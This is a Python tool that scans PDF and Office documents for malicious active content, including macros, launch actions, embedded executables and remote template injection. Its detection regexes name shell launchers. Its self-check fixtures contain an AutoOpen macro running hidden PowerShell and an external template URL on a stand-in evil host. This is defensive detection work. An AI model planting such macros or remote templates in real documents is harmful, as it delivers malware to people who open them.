"""document_payload_deep_extractor.py -- Pure Python zero-dep PDF/OOXML/OLE2/RTF stage-2 payload extractor.

Safely inspects PDF, OOXML (`.docx`/`.xlsx`/`.pptx`/`.docm`/`.xlsm`/`.pptm`),
legacy OLE2 (`.doc`/`.xls`/`.ppt`/`.dot`/`.xlt`/`.pot`), and RTF documents
in-memory with strict bounded stream decompression and zip-bomb guards (zero external deps,
zero hand-tuned weights, zero local PII):
  * PDF:
      - `doc.pdf.js_or_launch_action` (`medium`): `/JavaScript`, `/JS`, `/Launch`, `/OpenAction`, `/AA`.
      - `doc.pdf.embedded_executable` (`high`): raw or zlib-inflated stream containing embedded
        ELF, PE, Mach-O, or ZIP magic bytes.
  * OOXML:
      - `doc.ooxml.external_template_injection` (`high`): `TargetMode="External"` remote template
        or OLE target in `*.rels`.
      - `doc.ooxml.vba_macro_with_shell` (`high`): `vbaProject.bin` or `embeddings/*.bin`
        containing shell/PowerShell/mshta/cmd execution markers.
  * Legacy OLE2 (CFB):
      - `doc.ole.vba_macro` (`high`): VBA storage/project streams (`VBA`, `Macros`, `_VBA_PROJECT`)
        parsed via pure-Python CFB directory/FAT walk.
      - `doc.ole.active_object` (`high`/`medium`): embedded OLE object/package streams
        (`ObjectPool`, `Ole10Native`, `\x01Ole`, `Package`) or embedded executable magic.

CLI:
    python document_payload_deep_extractor.py [<file>] [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import io
import json
import os
import re
import tempfile
import threading
import time
import zipfile
import zlib
from pathlib import Path
from typing import Any

__all__ = [
    "SCHEMA_VERSION",
    "extract_document_payloads",
    "main",
]

SCHEMA_VERSION = "rewb.doc_payload_deep.v1"

_DEFAULT_MAX_DISK_RATIO = 0.15
_DEFAULT_MAX_MEMBER_BYTES = 4 * 1024 * 1024
_MAX_PDF_BYTES = 32 * 1024 * 1024
_MAX_STREAMS = 256
_MAX_ZIP_MEMBERS = 2048

_PDF_ACTION_RE = re.compile(rb"/(JavaScript|JS|Launch|OpenAction|AA)\b")
_PDF_STREAM_RE = re.compile(rb"stream\r?\n(.*?)\r?\nendstream", re.DOTALL)

_EXTERNAL_REL_RE = re.compile(
    rb'TargetMode\s*=\s*["\']External["\'][^>]{0,400}Target\s*=\s*["\']([^"\']+)["\']|'
    rb'Target\s*=\s*["\']([^"\']+)["\'][^>]{0,400}TargetMode\s*=\s*["\']External["\']',
    re.IGNORECASE,
)
_VBA_SHELL_RE = re.compile(
    rb"(?:powershell(?:\.exe)?|cmd(?:\.exe)?\s*/c|wscript\.shell|mshta(?:\.exe)?|"
    rb"certutil(?:\.exe)?\s+-urlcache|bitsadmin|rundll32(?:\.exe)?)",
    re.IGNORECASE,
)

_EMBEDDED_MAGICS: tuple[tuple[str, bytes], ...] = (
    ("elf", b"\x7fELF"),
    ("zip", b"PK\x03\x04"),
    ("macho_le64", b"\xcf\xfa\xed\xfe"),
    ("macho_be64", b"\xfe\xed\xfa\xcf"),
    ("macho_fat", b"\xca\xfe\xba\xbe"),
)


def _safe_basename(raw: str | Path) -> str:
    text = str(raw).replace("\\", "/").rstrip("/")
    return text.rsplit("/", 1)[-1] if "/" in text else (text or "document")


_CFB_MAGIC = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
_CFB_ENDOFCHAIN = 0xFFFFFFFE
_CFB_FREESECT = 0xFFFFFFFF
_CFB_DIFSECT = 0xFFFFFFFC
_CFB_FATSECT = 0xFFFFFFFD
_CFB_MAX_DIR_ENTRIES = 4096
_CFB_MAX_STREAM_COUNT = 512

_OLE_VBA_STRONG_RE = re.compile(r"(?:vba|_vba_project|^macros$)", re.IGNORECASE)
_OLE_OBJECT_NAME_RE = re.compile(
    r"(?:^objectpool$|ole10native|objinfo|^package$|^\x01ole|^\x01objinfo$|^mbedding\d+$|^oleobject$)",
    re.IGNORECASE,
)
_OLE_OBJECT_CONTENT_MARKERS = (
    b"Ole10Native",
    b"\x01Ole10Native",
    b"ObjectPool",
)


def _u16(data: bytes, off: int) -> int:
    return int.from_bytes(data[off : off + 2], "little") if off + 2 <= len(data) else 0


def _u32(data: bytes, off: int) -> int:
    return int.from_bytes(data[off : off + 4], "little") if off + 4 <= len(data) else 0


def _u64(data: bytes, off: int) -> int:
    return int.from_bytes(data[off : off + 8], "little") if off + 8 <= len(data) else 0


def _cfb_read_sector(data: bytes, sid: int, sec_size: int) -> bytes:
    if sid < 0 or sid > 0xFFFFFFFA:
        return b""
    off = (sid + 1) * sec_size
    if off < sec_size or off >= len(data):
        return b""
    return data[off : off + sec_size]


def _cfb_chain(fat: list[int], start: int, limit: int) -> list[int]:
    out: list[int] = []
    seen: set[int] = set()
    sid = start
    while sid <= 0xFFFFFFFA and sid < len(fat) and sid not in seen and len(out) < limit:
        seen.add(sid)
        out.append(sid)
        sid = fat[sid]
    return out


def _cfb_extract_streams(data: bytes, max_member_bytes: int) -> list[tuple[str, bytes]]:
    """Minimal bounded CFB/OLE2 reader: returns (name, bytes) for directory streams."""
    if len(data) < 512 or not data.startswith(_CFB_MAGIC):
        return []
    sec_shift = _u16(data, 0x1E)
    if sec_shift < 7 or sec_shift > 16:
        return []
    sec_size = 1 << sec_shift
    mini_shift = _u16(data, 0x20)
    if mini_shift < 1 or mini_shift > sec_shift:
        return []
    mini_sec_size = 1 << mini_shift
    mini_cutoff = _u32(data, 0x38) or 0x1000

    num_fat = _u32(data, 0x2C)
    first_dir = _u32(data, 0x30)
    first_mini_fat = _u32(data, 0x3C)
    num_mini_fat = _u32(data, 0x40)
    first_difat = _u32(data, 0x44)

    difat: list[int] = []
    for i in range(109):
        sid = _u32(data, 0x4C + i * 4)
        if sid <= 0xFFFFFFFA:
            difat.append(sid)
    difat_sid = first_difat
    difat_seen: set[int] = set()
    while difat_sid <= 0xFFFFFFFA and difat_sid not in difat_seen and len(difat_seen) < 512:
        difat_seen.add(difat_sid)
        sec = _cfb_read_sector(data, difat_sid, sec_size)
        if len(sec) < sec_size:
            break
        words = sec_size // 4
        for i in range(words - 1):
            sid = int.from_bytes(sec[i * 4 : i * 4 + 4], "little")
            if sid <= 0xFFFFFFFA:
                difat.append(sid)
        difat_sid = int.from_bytes(sec[(words - 1) * 4 : words * 4], "little")

    fat: list[int] = []
    for sid in difat[: max(0, min(num_fat, 4096))]:
        sec = _cfb_read_sector(data, sid, sec_size)
        if len(sec) < sec_size:
            continue
        fat.extend(int.from_bytes(sec[i : i + 4], "little") for i in range(0, sec_size, 4))

    def stream_from_fat(start: int, size: int) -> bytes:
        budget = min(size, max_member_bytes)
        out = bytearray()
        for sid in _cfb_chain(fat, start, _CFB_MAX_STREAM_COUNT):
            sec = _cfb_read_sector(data, sid, sec_size)
            if not sec:
                break
            out.extend(sec)
            if len(out) >= budget:
                break
        return bytes(out[:budget])

    dir_bytes = bytearray()
    for sid in _cfb_chain(fat, first_dir, _CFB_MAX_STREAM_COUNT):
        sec = _cfb_read_sector(data, sid, sec_size)
        if not sec:
            break
        dir_bytes.extend(sec)
        if len(dir_bytes) >= _CFB_MAX_DIR_ENTRIES * 128:
            break

    entries: list[tuple[str, int, int, int]] = []
    for i in range(min(len(dir_bytes) // 128, _CFB_MAX_DIR_ENTRIES)):
        ent = dir_bytes[i * 128 : (i + 1) * 128]
        etype = ent[0x42]
        if etype not in (1, 2, 5):
            continue
        name_len = _u16(ent, 0x40)
        if name_len < 2 or name_len > 64:
            continue
        name = ent[: name_len - 2].decode("utf-16-le", errors="ignore")
        start = _u32(ent, 0x74)
        size = _u64(ent, 0x78)
        entries.append((name, etype, start, size))

    # Mini stream: root entry holds it; small streams live in the mini FAT chain.
    root_start = 0
    root_size = 0
    for _name, etype, start, size in entries:
        if etype == 5:
            root_start, root_size = start, size
            break
    mini_stream = b""
    mini_fat: list[int] = []
    if root_size and fat:
        mini_stream = stream_from_fat(root_start, min(root_size, max_member_bytes))
        for sid in _cfb_chain(fat, first_mini_fat, max(0, min(num_mini_fat, 4096))):
            sec = _cfb_read_sector(data, sid, sec_size)
            if len(sec) < sec_size:
                continue
            mini_fat.extend(int.from_bytes(sec[i : i + 4], "little") for i in range(0, sec_size, 4))

    def stream_from_mini(start: int, size: int) -> bytes:
        budget = min(size, max_member_bytes)
        out = bytearray()
        for msid in _cfb_chain(mini_fat, start, _CFB_MAX_STREAM_COUNT * 8):
            off = msid * mini_sec_size
            if off + mini_sec_size > len(mini_stream):
                break
            out.extend(mini_stream[off : off + mini_sec_size])
            if len(out) >= budget:
                break
        return bytes(out[:budget])

    streams: list[tuple[str, bytes]] = []
    for name, etype, start, size in entries:
        if etype != 2 or size <= 0:
            continue
        if len(streams) >= _CFB_MAX_STREAM_COUNT:
            break
        blob = (
            stream_from_mini(start, size)
            if size < mini_cutoff and mini_stream
            else stream_from_fat(start, size)
        )
        streams.append((name, blob))
    return streams


def _scan_ole2_bytes(data: bytes, basename: str, max_member_bytes: int) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    streams = _cfb_extract_streams(data, max_member_bytes)
    names = [name for name, _blob in streams]
    strong_vba = sorted({n for n in names if _OLE_VBA_STRONG_RE.search(n)})
    vba_markers: list[str] = []
    if strong_vba:
        vba_markers = sorted(set(strong_vba) | {n for n in names if n.lower() == "dir"})

    object_names = sorted({n for n in names if _OLE_OBJECT_NAME_RE.search(n)})
    content_markers: set[str] = set()
    embedded_magics: set[str] = set()
    shell_tokens: set[str] = set()
    for _name, blob in streams:
        for marker in _OLE_OBJECT_CONTENT_MARKERS:
            if marker in blob:
                content_markers.add(marker.decode("ascii", errors="replace").lstrip("\x01"))
        for label in _detect_embedded_magics(blob):
            if label in {"pe", "elf", "macho_le64", "macho_be64", "macho_fat"}:
                embedded_magics.add(label)
        if vba_markers:
            for m in _VBA_SHELL_RE.finditer(blob):
                shell_tokens.add(m.group(0).decode("ascii", errors="replace").lower())

    if vba_markers:
        findings.append({
            "rule": "doc.ole.vba_macro",
            "severity": "high",
            "message": (
                f"Legacy OLE2 {basename} embeds VBA macro marker(s): "
                f"{', '.join(vba_markers[:6])}"
            ),
            "evidence": {
                "vba_markers": vba_markers[:8],
                "streams_scanned": len(streams),
                "shell_tokens": sorted(shell_tokens)[:12],
            },
        })

    active_markers = sorted(set(object_names) | content_markers)
    if active_markers or embedded_magics:
        exec_present = bool(embedded_magics) or bool(shell_tokens)
        findings.append({
            "rule": "doc.ole.active_object",
            "severity": "high" if exec_present else "medium",
            "message": (
                f"Legacy OLE2 {basename} contains embedded/active object markers"
                + (f" with executable payload(s): {', '.join(sorted(embedded_magics))}" if embedded_magics else "")
            ),
            "evidence": {
                "object_markers": active_markers[:8],
                "embedded_payload_types": sorted(embedded_magics),
                "streams_scanned": len(streams),
            },
        })

    return findings, {
        "format": "ole2",
        "streams_scanned": len(streams),
        "stream_names": sorted(set(names))[:32],
        "vba_marker_count": len(vba_markers),
        "object_marker_count": len(active_markers),
        "embedded_payload_types": sorted(embedded_magics),
    }


def _detect_embedded_magics(blob: bytes) -> list[str]:
    hits: list[str] = []
    for label, magic in _EMBEDDED_MAGICS:
        if magic in blob:
            hits.append(label)
    mz_pos = blob.find(b"MZ")
    if mz_pos != -1 and b"PE\x00\x00" in blob[mz_pos : mz_pos + 1024]:
        hits.append("pe")
    return sorted(set(hits))


def _bounded_zlib_inflate(raw_stream: bytes, max_bytes: int) -> bytes:
    if not raw_stream:
        return b""
    for wbits in (zlib.MAX_WBITS, -zlib.MAX_WBITS):
        try:
            dobj = zlib.decompressobj(wbits)
            return dobj.decompress(raw_stream, max_bytes)
        except zlib.error:
            continue
    return b""


def _scan_pdf_bytes(data: bytes, basename: str, max_member_bytes: int) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    action_tokens = sorted({m.group(1).decode("ascii", errors="replace") for m in _PDF_ACTION_RE.finditer(data)})
    if action_tokens:
        tok_set = set(action_tokens)
        auto_exec = bool(tok_set & {"OpenAction", "AA"}) and bool(tok_set & {"JavaScript", "JS", "Launch"})
        findings.append({
            "rule": "doc.pdf.js_or_launch_action",
            "severity": "high" if auto_exec else "medium",
            "message": f"PDF {basename} contains active script/launch action(s): {', '.join(action_tokens)}",
            "evidence": {"actions": action_tokens, "auto_exec": auto_exec},
        })

    embedded_hits: set[str] = set()
    streams_scanned = 0
    for idx, sm in enumerate(_PDF_STREAM_RE.finditer(data)):
        if idx >= _MAX_STREAMS:
            break
        streams_scanned += 1
        raw_s = sm.group(1)[:max_member_bytes]
        embedded_hits.update(_detect_embedded_magics(raw_s))
        inflated = _bounded_zlib_inflate(raw_s, max_member_bytes)
        if inflated:
            embedded_hits.update(_detect_embedded_magics(inflated))

    if embedded_hits:
        findings.append({
            "rule": "doc.pdf.embedded_executable",
            "severity": "high",
            "message": f"PDF {basename} embeds executable/archive payload(s) in stream(s): {', '.join(sorted(embedded_hits))}",
            "evidence": {"payload_types": sorted(embedded_hits), "streams_scanned": streams_scanned},
        })

    return findings, {"format": "pdf", "streams_scanned": streams_scanned, "actions": action_tokens}


def _scan_ooxml_bytes(data: bytes, basename: str, max_member_bytes: int) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    external_targets: list[str] = []
    vba_shell_tokens: set[str] = set()
    vba_members: list[str] = []
    members_scanned = 0

    with zipfile.ZipFile(io.BytesIO(data), "r") as zf:
        for idx, info in enumerate(zf.infolist()):
            if idx >= _MAX_ZIP_MEMBERS:
                break
            norm = info.filename.replace("\\", "/")
            if ".." in norm.split("/"):
                continue
            members_scanned += 1
            if info.file_size <= 0 or info.file_size > max_member_bytes:
                continue

            low = norm.lower()
            if low.endswith(".rels"):
                raw = zf.read(info)[:max_member_bytes]
                for m in _EXTERNAL_REL_RE.finditer(raw):
                    tgt = (m.group(1) or m.group(2) or b"").decode("utf-8", errors="replace").strip()
                    if tgt:
                        external_targets.append(tgt[:160])
            elif low.endswith("vbaproject.bin") or ("/embeddings/" in low and low.endswith(".bin")):
                raw = zf.read(info)[:max_member_bytes]
                vba_members.append(_safe_basename(norm))
                for m in _VBA_SHELL_RE.finditer(raw):
                    vba_shell_tokens.add(m.group(0).decode("ascii", errors="replace").lower())

    if external_targets:
        findings.append({
            "rule": "doc.ooxml.external_template_injection",
            "severity": "high",
            "message": f"OOXML {basename} declares {len(external_targets)} external relationship target(s)",
            "evidence": {"external_targets": sorted(set(external_targets))[:8]},
        })

    if vba_shell_tokens:
        findings.append({
            "rule": "doc.ooxml.vba_macro_with_shell",
            "severity": "high",
            "message": f"OOXML {basename} VBA/OLE stream contains shell execution launcher(s)",
            "evidence": {
                "members": sorted(set(vba_members))[:8],
                "shell_tokens": sorted(vba_shell_tokens)[:12],
            },
        })

    return findings, {
        "format": "ooxml",
        "members_scanned": members_scanned,
        "external_rel_count": len(external_targets),
        "vba_member_count": len(vba_members),
    }


def _scan_rtf_via_office(raw: bytes) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    meta: dict[str, Any] = {"format": "rtf"}
    try:
        import office_rtf_ole_audit  # noqa: PLC0415

        for item in office_rtf_ole_audit._audit_rtf_bytes(raw):
            findings.append({
                "rule": str(item.rule),
                "severity": str(item.severity),
                "message": str(item.message),
                "evidence": dict(item.evidence or {}),
            })
    except Exception:  # noqa: BLE001
        pass
    meta["rtf_findings"] = len(findings)
    return findings, meta


_OLETOOLS_ENV = "REWB_DOC_OLETOOLS"
_OLETOOLS_TIMEOUT_S = 3.0
_OLETOOLS_STATE = "untried"


def _oletools_enabled() -> bool:
    return os.environ.get(_OLETOOLS_ENV, "").strip().lower() in {"1", "true", "yes", "on"}


def _enrich_office_with_oletools(target: Path) -> list[dict[str, Any]]:
    """Optional, opt-in (REWB_DOC_OLETOOLS=1) bounded oletools enrichment.

    Disabled by default so the synchronous deep-scan path never blocks on a slow or
    contending oletools import; once a probe times out, enrichment stays off for the
    rest of the process.
    """
    global _OLETOOLS_STATE
    if _OLETOOLS_STATE == "timeout" or not _oletools_enabled():
        return []
    doc_holder: list[Any] = []

    def _worker() -> None:
        try:
            import oletools_macro_deobf  # noqa: PLC0415

            if not getattr(oletools_macro_deobf, "_HAS_OLETOOLS", False):
                return
            doc_holder.append(oletools_macro_deobf.deobfuscate_office_macros(str(target)))
        except Exception:  # noqa: BLE001
            return

    worker = threading.Thread(target=_worker, name="doc-oletools-enrich", daemon=True)
    worker.start()
    worker.join(_OLETOOLS_TIMEOUT_S)
    if worker.is_alive():
        _OLETOOLS_STATE = "timeout"
        return []
    if not doc_holder:
        return []
    doc = doc_holder[0]
    out: list[dict[str, Any]] = []
    for item in getattr(doc, "findings", ()) or ():
        rule = getattr(item, "rule", "")
        if not rule:
            continue
        out.append({
            "rule": str(rule),
            "severity": str(getattr(item, "severity", "info")),
            "message": str(getattr(item, "message", "")),
            "evidence": dict(getattr(item, "evidence", {}) or {}),
            "authority": "enrichment",
        })
    return out


def _enrich_pdf_with_qpdf(target: Path) -> list[dict[str, Any]]:
    """Optional QPDF object-graph enrichment for PDFs; returns [] when qpdf binary is absent."""
    try:
        import floss_qpdf_adapter  # noqa: PLC0415

        if not floss_qpdf_adapter.find_qpdf_binary():
            return []
        res = floss_qpdf_adapter.run_qpdf_inspect(target)
    except Exception:  # noqa: BLE001
        return []
    if not isinstance(res, dict) or not res.get("available"):
        return []
    out: list[dict[str, Any]] = []
    for item in res.get("findings") or ():
        if isinstance(item, dict) and item.get("rule"):
            row = dict(item)
            row["authority"] = "enrichment"
            out.append(row)
    return out


def extract_document_payloads(
    path: str | Path,
    *,
    max_disk_ratio: float = _DEFAULT_MAX_DISK_RATIO,
    max_member_bytes: int = _DEFAULT_MAX_MEMBER_BYTES,
) -> dict[str, Any]:
    """Inspect a PDF or Office (OOXML/OLE2/RTF) document safely and return deterministic findings."""
    started = time.perf_counter()
    target = Path(path)
    if not target.is_file():
        raise FileNotFoundError(f"document not found: {target.name}")
    if max_disk_ratio <= 0.0 or max_disk_ratio > 1.0:
        raise ValueError(f"max_disk_ratio must be in (0, 1], got {max_disk_ratio!r}")

    basename = _safe_basename(target)
    with target.open("rb") as fh:
        raw = fh.read(_MAX_PDF_BYTES)

    if b"%PDF-" in raw[:1024]:
        findings, meta = _scan_pdf_bytes(raw, basename, max_member_bytes)
        qpdf_findings = _enrich_pdf_with_qpdf(target)
        if qpdf_findings:
            findings.extend(qpdf_findings)
            meta["qpdf_enriched"] = True
    elif raw.startswith(b"PK\x03\x04"):
        findings, meta = _scan_ooxml_bytes(raw, basename, max_member_bytes)
        ole_findings = _enrich_office_with_oletools(target)
        if ole_findings:
            findings.extend(ole_findings)
            meta["oletools_enriched"] = True
    elif raw.startswith(_CFB_MAGIC):
        findings, meta = _scan_ole2_bytes(raw, basename, max_member_bytes)
        ole_findings = _enrich_office_with_oletools(target)
        if ole_findings:
            findings.extend(ole_findings)
            meta["oletools_enriched"] = True
    elif raw.lstrip()[:5] == b"{\\rtf":
        findings, meta = _scan_rtf_via_office(raw)
        ole_findings = _enrich_office_with_oletools(target)
        if ole_findings:
            findings.extend(ole_findings)
            meta["oletools_enriched"] = True
    else:
        findings, meta = [], {"format": "unknown"}

    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "artifact_name": basename,
        "byte_size": len(raw),
        "document_meta": meta,
        "findings": findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _build_synthetic_cfb(stream_specs: list[tuple[str, bytes]]) -> bytes:
    """Build a minimal 512-byte-sector CFB/OLE2 container for self-check fixtures."""
    sec_size = 512
    sectors: list[bytes] = []
    fat: list[int] = []

    def alloc_sectors(blob: bytes) -> tuple[int, int]:
        if len(blob) % sec_size:
            blob = blob + b"\x00" * (sec_size - len(blob) % sec_size)
        first = len(sectors)
        count = len(blob) // sec_size
        for i in range(count):
            sectors.append(blob[i * sec_size : (i + 1) * sec_size])
            fat.append(first + i + 1 if i + 1 < count else _CFB_ENDOFCHAIN)
        return first, len(blob)

    starts: list[tuple[int, int]] = []
    for _name, blob in stream_specs:
        # pad to >= mini cutoff so streams always live in the regular FAT
        padded = blob + b"\x00" * max(0, 0x1000 - len(blob))
        starts.append(alloc_sectors(padded))

    def record(name: str, etype: int, start: int, size: int) -> bytes:
        raw_name = name.encode("utf-16-le") + b"\x00\x00"
        ent = bytearray(128)
        ent[: len(raw_name)] = raw_name
        ent[0x40:0x42] = len(raw_name).to_bytes(2, "little")
        ent[0x42] = etype
        ent[0x74:0x78] = start.to_bytes(4, "little")
        ent[0x78:0x80] = size.to_bytes(8, "little")
        return bytes(ent)

    dir_blob = record("Root Entry", 5, _CFB_ENDOFCHAIN, 0)
    for (name, _blob), (start, size) in zip(stream_specs, starts, strict=True):
        dir_blob += record(name, 2, start, size)
    first_dir, _dir_size = alloc_sectors(dir_blob)

    fat_sector_id = len(sectors)
    while len(fat) < fat_sector_id:
        fat.append(_CFB_FREESECT)
    fat.append(_CFB_FATSECT)
    fat_bytes = b"".join(
        int(entry).to_bytes(4, "little") for entry in fat[: sec_size // 4]
    )
    fat_bytes += b"\xff" * (sec_size - len(fat_bytes))
    sectors.append(fat_bytes)

    header = bytearray(sec_size)
    header[0:8] = _CFB_MAGIC
    header[0x18:0x1A] = (0x003E).to_bytes(2, "little")
    header[0x1A:0x1C] = (0x0003).to_bytes(2, "little")
    header[0x1C:0x1E] = (0xFFFE).to_bytes(2, "little")
    header[0x1E:0x20] = (9).to_bytes(2, "little")
    header[0x20:0x22] = (6).to_bytes(2, "little")
    header[0x2C:0x30] = (1).to_bytes(4, "little")
    header[0x30:0x34] = first_dir.to_bytes(4, "little")
    header[0x38:0x3C] = (0x1000).to_bytes(4, "little")
    header[0x3C:0x40] = _CFB_ENDOFCHAIN.to_bytes(4, "little")
    header[0x44:0x48] = _CFB_ENDOFCHAIN.to_bytes(4, "little")
    header[0x4C:0x50] = fat_sector_id.to_bytes(4, "little")
    for i in range(1, 109):
        header[0x4C + i * 4 : 0x50 + i * 4] = _CFB_FREESECT.to_bytes(4, "little")
    return bytes(header) + b"".join(sectors)


def _self_check() -> dict[str, Any]:
    with tempfile.TemporaryDirectory(prefix="doc_payload_sc_") as td:
        tmp = Path(td)

        # 1. Malicious PDF: /OpenAction + /JavaScript + zlib-compressed ELF payload stream
        elf_stream = zlib.compress(b"\x7fELF\x02\x01\x01" + b"\x00" * 64)
        mal_pdf = tmp / "malicious.pdf"
        mal_pdf.write_bytes(
            b"%PDF-1.7\n1 0 obj\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n"
            b"2 0 obj\n<< /Filter /FlateDecode /Length "
            + str(len(elf_stream)).encode("ascii")
            + b" >>\nstream\n"
            + elf_stream
            + b"\nendstream\nendobj\n%%EOF\n"
        )
        pdf_res = extract_document_payloads(mal_pdf)
        pdf_rules = {f["rule"] for f in pdf_res["findings"]}

        # 2. Malicious OOXML (.docm): external template rel + vbaProject.bin with powershell launcher
        mal_docm = tmp / "malicious.docm"
        with zipfile.ZipFile(mal_docm, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "word/_rels/settings.xml.rels",
                '<?xml version="1.0"?><Relationships><Relationship Id="rId1" '
                'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                'Target="https://evil.invalid/stage2.dotm" TargetMode="External"/></Relationships>',
            )
            zf.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\x00\x00powershell.exe -nop -w hidden")
        docm_res = extract_document_payloads(mal_docm)
        docm_rules = {f["rule"] for f in docm_res["findings"]}

        # 3. Clean PDF
        clean_pdf = tmp / "clean.pdf"
        clean_pdf.write_bytes(b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF\n")
        clean_res = extract_document_payloads(clean_pdf)

        # 4. Legacy OLE2 .doc with VBA storage + embedded Ole10Native object carrying PE
        mal_doc = tmp / "malicious.doc"
        mal_doc.write_bytes(
            _build_synthetic_cfb([
                ("VBA", b"attribute vb_name = \"Module1\"\r\n"),
                (
                    "Module1",
                    b'Sub AutoOpen()\r\nShell "powershell.exe -nop -w hidden -enc AAAA"\r\nEnd Sub\r\n',
                ),
                ("ObjectPool", b"_/\x01Ole10Native\x00"),
                ("\x01Ole10Native", b"\x01\x00\x00\x03" + b"MZ" + b"\x90" * 64 + b"PE\x00\x00"),
            ])
        )
        doc_res = extract_document_payloads(mal_doc)
        doc_rules = {f["rule"] for f in doc_res["findings"]}

        clean_doc = tmp / "clean.dot"
        clean_doc.write_bytes(_build_synthetic_cfb([("WordDocument", b"plain document body")]))
        clean_doc_res = extract_document_payloads(clean_doc)

        pii_clean = td not in json.dumps(pdf_res) and td not in json.dumps(docm_res) and td not in json.dumps(doc_res)
        ok = (
            pdf_res["schema"] == SCHEMA_VERSION
            and {"doc.pdf.js_or_launch_action", "doc.pdf.embedded_executable"} <= pdf_rules
            and {"doc.ooxml.external_template_injection", "doc.ooxml.vba_macro_with_shell"} <= docm_rules
            and {"doc.ole.vba_macro", "doc.ole.active_object"} <= doc_rules
            and len(clean_res["findings"]) == 0
            and len(clean_doc_res["findings"]) == 0
            and pii_clean
        )
        return {
            "schema": SCHEMA_VERSION,
            "pass": ok,
            "pdf_rules": sorted(pdf_rules),
            "docm_rules": sorted(docm_rules),
            "doc_ole_rules": sorted(doc_rules),
            "clean_findings": len(clean_res["findings"]),
            "clean_ole_findings": len(clean_doc_res["findings"]),
            "pii_clean": pii_clean,
            "elapsed_ms": round(pdf_res["elapsed_ms"] + docm_res["elapsed_ms"] + doc_res["elapsed_ms"], 3),
        }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Pure Python zero-dep PDF/OOXML/OLE2/RTF stage-2 payload extractor.")
    parser.add_argument("document", nargs="?", default=None, help="Path to PDF, OOXML, legacy OLE2, or RTF document")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON")
    parser.add_argument("--self-check", action="store_true", help="Run built-in synthetic PDF + OOXML + OLE2 self-check")
    args = parser.parse_args(argv)

    if args.self_check:
        res = _self_check()
        print(json.dumps(res, indent=None if args.compact else 2))
        return 0 if res["pass"] else 1

    if not args.document:
        parser.error("document path is required unless --self-check is passed")

    res = extract_document_payloads(args.document)
    print(json.dumps(res, indent=None if args.compact else 2, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
